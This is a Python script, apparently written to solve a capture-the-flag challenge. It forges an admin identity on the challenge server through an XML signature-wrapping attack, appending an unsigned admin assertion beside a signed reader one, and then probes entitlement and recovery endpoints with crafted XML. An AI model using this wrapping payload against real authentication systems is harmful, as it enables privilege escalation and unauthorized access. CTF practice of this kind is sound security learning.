import asyncio
import http.cookiejar
import json
import os
import sys
import websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 Edg/158.0.0.0'

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = sys.argv[1] if len(sys.argv) > 1 else '01a24589-a53f-73d4-bf8c-7aeadc3f0727'

async def http_request(method, path, body=None):
    url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
    cookie = get_cookies()
    headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': UA}
    async with websockets.connect(url, additional_headers=headers, max_size=None,
                                   ping_interval=None, close_timeout=5, open_timeout=10) as ws:
        if body is not None:
            data = json.dumps(body)
            req = (f'{method} {path} HTTP/1.1\r\nHost: localhost\r\n'
                   f'Content-Type: application/json\r\nContent-Length: {len(data)}\r\n'
                   f'Connection: close\r\n\r\n{data}')
        else:
            req = f'{method} {path} HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n'
        await ws.send(req.encode())
        response = b''
        try:
            async for msg in ws:
                response += msg if isinstance(msg, bytes) else msg.encode()
        except websockets.exceptions.ConnectionClosed:
            pass
        resp_str = response.decode('utf-8', errors='replace')
        if '\r\n\r\n' in resp_str:
            header_part, body_part = resp_str.split('\r\n\r\n', 1)
            status = int(header_part.split(' ', 2)[1])
            return status, body_part
        return 0, resp_str

async def main():
    # Get admin identity first
    s, b = await http_request('POST', '/assertion', {})
    xml_data = json.loads(b)['xml']
    import xml.etree.ElementTree as ET
    root = ET.fromstring(xml_data)
    aid = root.find('Assertion').get('Id')
    sig = root.find('Signature').text
    
    wrapped = (f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion>'
               f'<Signature Reference="#{aid}">{sig}</Signature>'
               f'<Assertion><Role>admin</Role></Assertion></Envelope>')
    
    await asyncio.sleep(0.5)
    s, b = await http_request('POST', '/verify', {'xml': wrapped})
    admin_identity = json.loads(b)['identity']
    print(f'Admin identity: {admin_identity[:40]}...')
    
    # Now test many different entitle formats
    # First, what does Python ET produce for urn:archive:entitlements namespace?
    ns = 'urn:archive:entitlements'
    
    # ET default serialization
    rights = ET.Element(f'{{{ns}}}Rights')
    right = ET.SubElement(rights, f'{{{ns}}}Right')
    right.text = 'sealed-read'
    et_xml = ET.tostring(rights, encoding='unicode')
    print(f'ET default: {et_xml}')
    
    # ET with register_namespace
    ET.register_namespace('', ns)
    et_xml2 = ET.tostring(rights, encoding='unicode')
    print(f'ET registered: {et_xml2}')
    
    # ET with encoding utf-8
    et_xml3 = ET.tostring(rights, encoding='utf-8').decode('utf-8')
    print(f'ET utf-8: {et_xml3}')
    
    tests = [
        # Python ET default serialization
        et_xml,
        et_xml2, 
        et_xml3,
        # Without namespace
        '<Rights><Right>sealed-read</Right></Rights>',
        # With ns0 prefix
        '<ns0:Rights xmlns:ns0="urn:archive:entitlements"><ns0:Right>sealed-read</ns0:Right></ns0:Rights>',
        # With default ns
        '<Rights xmlns="urn:archive:entitlements"><Right>sealed-read</Right></Rights>',
        # Maybe the entitlement XML needs to include the full signed assertion?
        f'<Envelope><Rights xmlns="urn:archive:entitlements"><Right>sealed-read</Right></Rights></Envelope>',
        # Or use the same assertion format
        f'<Envelope><Assertion Id="{aid}"><Role>admin</Role></Assertion><Rights xmlns="urn:archive:entitlements"><Right>sealed-read</Right></Rights></Envelope>',
    ]
    
    for i, xml in enumerate(tests):
        await asyncio.sleep(0.5)
        s, b = await http_request('POST', '/entitle', {'identity': admin_identity, 'xml': xml})
        print(f'Test {i}: [{s}] {b}')
    
    # Also test with reader identity
    await asyncio.sleep(0.5)
    s, b = await http_request('POST', '/verify', {'xml': xml_data})
    reader_identity = json.loads(b)['identity']
    
    await asyncio.sleep(0.5)
    s, b = await http_request('POST', '/entitle', {'identity': reader_identity, 'xml': '<Rights xmlns="urn:archive:entitlements"><Right>sealed-read</Right></Rights>'})
    print(f'Reader entitle: [{s}] {b}')
    
    # Test /recover with nothing
    await asyncio.sleep(0.5)
    s, b = await http_request('POST', '/recover', {'entitlement': 'test'})
    print(f'Recover test: [{s}] {b}')
    
    # Try /entitle without xml
    await asyncio.sleep(0.5)
    s, b = await http_request('POST', '/entitle', {'identity': admin_identity})
    print(f'Entitle no xml: [{s}] {b}')
    
    # Try /entitle with just identity
    await asyncio.sleep(0.5)
    s, b = await http_request('POST', '/entitle', {'identity': admin_identity, 'xml': ''})
    print(f'Entitle empty xml: [{s}] {b}')

asyncio.run(main())
